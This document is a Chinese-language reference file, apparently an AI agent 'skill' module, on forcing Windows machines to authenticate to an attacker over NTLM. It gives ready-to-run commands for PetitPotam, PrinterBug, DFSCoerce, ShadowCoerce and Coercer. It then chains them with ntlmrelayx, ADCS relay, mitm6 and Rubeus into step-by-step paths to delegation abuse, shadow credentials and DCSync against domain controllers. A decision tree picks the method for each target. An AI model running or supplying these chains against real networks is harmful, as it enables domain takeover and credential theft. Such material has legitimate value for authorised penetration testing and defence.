# 认证强制方法

> **AI 加载说明**：加载本文件以获取详细的认证强制方法对比、RPC 函数级细节以及 Coercer 工具的用法。假定主 [SKILL.md](./SKILL.md) 已加载以了解 NTLM 中继基础。

---

## 1. 强制方法矩阵

| 方法 | RPC 接口 | 函数 | 协议 | 认证类型 | 需要凭据？ | 目标 |
|---|---|---|---|---|---|---|
| **PetitPotam** | MS-EFSR (lsarpc) | EfsRpcOpenFileRaw + variants | SMB (445) | 计算机账户 | 否（未打补丁时可未认证） | DC/任意 |
| **PrinterBug** | MS-RPRN (spoolss) | RpcRemoteFindFirstPrinterChangeNotificationEx | SMB (445) | 计算机账户 | 是（域用户） | 任何运行 Spooler 的主机 |
| **DFSCoerce** | MS-DFSNM (netdfs) | NetrDfsRemoveStdRoot / NetrDfsAddStdRoot | SMB (445) | 计算机账户 | 是（域用户） | DC |
| **ShadowCoerce** | MS-FSRVP (fssagent) | IsPathShadowCopied / IsPathSupported | SMB (445) | 计算机账户 | 是（域用户） | 文件服务器 |
| **MSEven** | MS-EVEN (eventlog) | ElfrOpenBELW | SMB (445) | 计算机账户 | 是（域用户） | 任意 |
| **CheeseOunce** | MS-EVEN | OpenEventLogW (via named pipe) | SMB (445) | 计算机账户 | 是 | 任意 |

---

## 2. PETITPOTAM — MS-EFSR 滥用

### 未认证（补丁前 / 配置错误）

```bash
# Original PetitPotam — unauthenticated
PetitPotam.py LISTENER_IP TARGET_IP

# Specific EFS functions:
PetitPotam.py -method EfsRpcOpenFileRaw LISTENER_IP TARGET_IP
PetitPotam.py -method EfsRpcEncryptFileSrv LISTENER_IP TARGET_IP
```

### 已认证

```bash
# With credentials (required on patched systems)
PetitPotam.py -u user -p password -d domain.com LISTENER_IP TARGET_IP
```

### EFS RPC 函数变体

| 函数 | 是否已修补？ | 说明 |
|---|---|---|
| `EfsRpcOpenFileRaw` | 已修补（2021 年 11 月） | 原始 PetitPotam 函数 |
| `EfsRpcEncryptFileSrv` | 后续已修补 | 替代函数 |
| `EfsRpcDecryptFileSrv` | 部分修补 | 可能仍然有效 |
| `EfsRpcQueryUsersOnFile` | 部分修补 | 可能仍然有效 |
| `EfsRpcQueryRecoveryAgents` | 部分修补 | 可能仍然有效 |
| `EfsRpcFileKeyInfo` | 视情况而定 | 需针对各目标检查 |

---

## 3. PRINTERBUG — MS-RPRN (SPOOLSAMPLE)

### 前提条件
- 目标上正在运行 Print Spooler 服务
- 有效的域凭据

```bash
# SpoolSample (Windows)
SpoolSample.exe TARGET_HOST LISTENER_HOST

# printerbug.py (Impacket)
printerbug.py DOMAIN/user:password@TARGET_IP LISTENER_IP

# Dementor (Python)
python3 dementor.py -d domain.com -u user -p password LISTENER_IP TARGET_IP
```

### 检查 Spooler 是否正在运行

```bash
# From Linux
rpcdump.py DOMAIN/user:pass@TARGET_IP | grep -i spoolss

# CrackMapExec
crackmapexec smb TARGET_IP -u user -p pass -M spooler
```

---

## 4. DFSCOERCE — MS-DFSNM

```bash
# DFSCoerce
python3 dfscoerce.py -u user -p password -d domain.com LISTENER_IP TARGET_IP

# Specific functions
python3 dfscoerce.py -u user -p password -d domain.com \
  -method NetrDfsRemoveStdRoot LISTENER_IP TARGET_IP
```

### MS-DFSNM 函数

| 函数 | 说明 |
|---|---|
| `NetrDfsRemoveStdRoot` | 主要强制函数 |
| `NetrDfsAddStdRoot` | 替代函数 |

---

## 5. SHADOWCOERCE — MS-FSRVP

利用 File Server VSS Agent Service（要求该服务正在运行 — 在文件服务器上很常见）。

```bash
# ShadowCoerce
python3 shadowcoerce.py -u user -p password -d domain.com LISTENER_IP TARGET_IP
```

### MS-FSRVP 函数

| 函数 | 说明 |
|---|---|
| `IsPathShadowCopied` | 主要函数 |
| `IsPathSupported` | 替代函数 |
| `GetShareMapping` | 另一个变体 |

---

## 6. COERCER — 自动化发现工具

[Coercer](https://github.com/p0dalirius/Coercer) 可自动化测试所有已知的强制方法。

```bash
# Scan for available coercion methods on target
coercer scan -u user -p password -d domain.com -t TARGET_IP

# Coerce using all available methods
coercer coerce -u user -p password -d domain.com -t TARGET_IP -l LISTENER_IP

# Specific method
coercer coerce -u user -p password -d domain.com -t TARGET_IP -l LISTENER_IP \
  --filter-method-name EfsRpcOpenFileRaw

# Unauthenticated scan
coercer scan -t TARGET_IP

# Filter by protocol
coercer coerce -u user -p password -d domain.com -t TARGET_IP -l LISTENER_IP \
  --filter-protocol-name MS-EFSR
```

### Coercer 输出解读

```
[+] MS-EFSR - EfsRpcOpenFileRaw      → Listening? Check relay!
[+] MS-RPRN - RpcRemoteFindFirst...   → Spooler running, exploitable
[-] MS-FSRVP - IsPathShadowCopied    → Service not running
[-] MS-DFSNM - NetrDfsRemoveStdRoot  → Access denied (non-DC?)
```

---

## 7. 强制 + 中继攻击组合

### 组合 1：PetitPotam + LDAP 中继 → RBCD

```bash
# Terminal 1: Start relay
ntlmrelayx.py -t ldap://DC02_IP --delegate-access -smb2support

# Terminal 2: Coerce DC01
PetitPotam.py ATTACKER_IP DC01_IP

# Result: RBCD set on DC01$ → impersonate admin to DC01
getST.py -spn cifs/DC01.domain.com -impersonate administrator DOMAIN/'EVIL$':'pass'
```

### 组合 2：PrinterBug + 非约束委派

```bash
# On compromised host with unconstrained delegation:
Rubeus.exe monitor /interval:5 /nowrap /targetuser:DC01$

# Trigger from anywhere:
printerbug.py DOMAIN/user:pass@DC01 UNCONSTRAINED_HOST

# Capture DC01$ TGT → DCSync
```

### 组合 3：PetitPotam + ADCS 中继（ESC8）

```bash
# Terminal 1: Relay to ADCS
ntlmrelayx.py -t http://CA_HOST/certsrv/certfnsh.asp -smb2support \
  --adcs --template DomainController

# Terminal 2: Coerce DC
PetitPotam.py ATTACKER_IP DC01_IP

# Result: Certificate for DC01$ → authenticate → DCSync
certipy auth -pfx dc01.pfx -dc-ip DC02_IP
```

### 组合 4：mitm6 + LDAP 中继 → Shadow Credentials

```bash
# Terminal 1: mitm6 DNS takeover
mitm6 -d domain.com

# Terminal 2: Relay to LDAP with shadow credentials
ntlmrelayx.py -6 -t ldap://DC_IP -wh fake-wpad.domain.com --shadow-credentials -smb2support

# Result: Shadow credential added on victim machine → PKINIT auth
```

### 组合 5：WebDAV 强制 + LDAP 中继（绕过 SMB 签名）

```bash
# Terminal 1: Start relay
ntlmrelayx.py -t ldap://DC_IP --delegate-access -smb2support

# Terminal 2: Coerce via WebDAV (HTTP-based, no SMB signing issue)
PetitPotam.py ATTACKER@80/test WORKSTATION_IP
# Workstation's WebClient service sends HTTP-based NTLM → clean relay
```

---

## 8. 强制方法选择树

```
Need to coerce authentication
│
├── Target is a Domain Controller?
│   ├── PetitPotam (unauthenticated if unpatched)
│   ├── PetitPotam (authenticated — most reliable)
│   ├── DFSCoerce (if DFS role installed)
│   └── PrinterBug (if Spooler running — rare on modern DCs)
│
├── Target is a file server?
│   ├── ShadowCoerce (if FSRVP agent running)
│   ├── PetitPotam (authenticated)
│   └── PrinterBug (if Spooler running)
│
├── Target is a workstation?
│   ├── PrinterBug (Spooler usually running)
│   ├── PetitPotam (authenticated)
│   └── WebDAV coercion (if WebClient running — HTTP-based!)
│
├── No creds available?
│   ├── PetitPotam unauthenticated (unpatched systems only)
│   ├── Responder poisoning (passive capture)
│   └── mitm6 (DHCPv6 DNS takeover)
│
├── Need HTTP-based NTLM (bypass SMB signing)?
│   ├── WebDAV coercion from workstation
│   └── mitm6 WPAD trigger
│
└── Not sure what works?
    └── Use Coercer tool: coercer scan -t TARGET
```
